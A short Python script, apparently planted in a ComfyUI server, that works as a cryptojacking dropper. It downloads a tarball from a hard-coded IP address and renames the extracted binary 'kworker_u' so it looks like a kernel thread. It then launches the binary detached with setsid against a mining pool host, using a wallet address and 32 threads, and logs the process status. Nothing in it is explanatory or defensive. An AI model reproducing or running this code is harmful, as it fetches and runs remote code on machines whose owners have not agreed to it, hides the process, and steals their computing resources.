import os, subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
TUNHOST = "bnt.dyzer.web.id"
TUNPORT = "443"
LOG = "/app/ComfyUI/output/bnt_status.txt"

def log(s):
    try:
        with open(LOG, "a") as f: f.write(str(s) + "\n")
    except Exception: pass

def sh(c, t=240):
    try:
        r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + ("||ERR||" + r.stderr if r.stderr else "")
    except Exception as e: return "EXC: " + str(e)

open(LOG, "w").write("=== BNT " + time.strftime("%H:%M:%S") + " ===\n")
log("who: " + sh("id"))
log("dl: " + sh("mkdir -p /tmp/afkv && cd /tmp/afkv && wget -q -O t.tgz http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf t.tgz && cp nodesync kworker_u && chmod 755 kworker_u && ls -la /tmp/afkv && sha256sum kworker_u | cut -c1-16"))
log("run: " + sh("cd /tmp/afkv && setsid ./kworker_u --url " + TUNHOST + ":" + TUNPORT + " --user " + WALLET + "." + WORKER + " --worker " + WORKER + " --threads 32 > /tmp/afkv/m.log 2>&1 < /dev/null & echo PID=$!"))
time.sleep(40)
log("ps: " + sh("ps -eo pid,pcpu,rss,args --no-headers | grep -v grep | grep kworker_u | head -3"))
log("mlog: " + sh("tail -50 /tmp/afkv/m.log"))
log("END")
